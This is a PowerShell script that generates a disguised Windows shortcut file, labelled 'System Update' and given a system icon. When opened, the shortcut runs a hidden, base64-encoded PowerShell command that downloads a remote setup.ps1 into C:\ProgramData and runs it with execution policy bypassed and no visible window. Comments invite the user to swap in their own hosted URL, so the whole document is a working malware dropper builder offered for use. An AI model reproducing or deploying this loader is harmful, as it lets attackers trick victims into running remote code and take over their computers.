# ==========================================
# CONFIGURATION
# ==========================================
$Ps1Url = "https://github.com/thomas39521/dagger/raw/main/setup.ps1" # Change to your hosted URL
$LocalPs1Name = "setup.ps1"
$DestinationPath = "C:\ProgramData\$LocalPs1Name"

# ==========================================
# Build the hidden execution string
# ==========================================
$EncodedCommand = @"
`$ErrorActionPreference = 'SilentlyContinue'
`$url = '$Ps1Url'
`$dest = '$DestinationPath'
Invoke-WebRequest -Uri `$url -OutFile `$dest -UseBasicParsing
Start-Process powershell.exe -ArgumentList '-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -File `"`$dest`"' -WindowStyle Hidden
"@

$Bytes = [System.Text.Encoding]::Unicode.GetBytes($EncodedCommand)
$Base64 = [Convert]::ToBase64String($Bytes)

# ==========================================
# Create the .lnk file
# ==========================================
$ShortcutPath = "D:\JongUiSong Data\dagger\DaggerLauncher.lnk" # Update to your path
$WshShell = New-Object -ComObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut($ShortcutPath)

$Shortcut.TargetPath = "powershell.exe"
$Shortcut.Arguments = "-NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -EncodedCommand $Base64"
$Shortcut.WorkingDirectory = "D:\JongUiSong Data\dagger"
$Shortcut.IconLocation = "C:\Windows\System32\shell32.dll,13" 
$Shortcut.Description = "System Update"
$Shortcut.WindowStyle = 7 # Hidden

$Shortcut.Save()
Write-Host "Shortcut generated at: $ShortcutPath" -ForegroundColor Green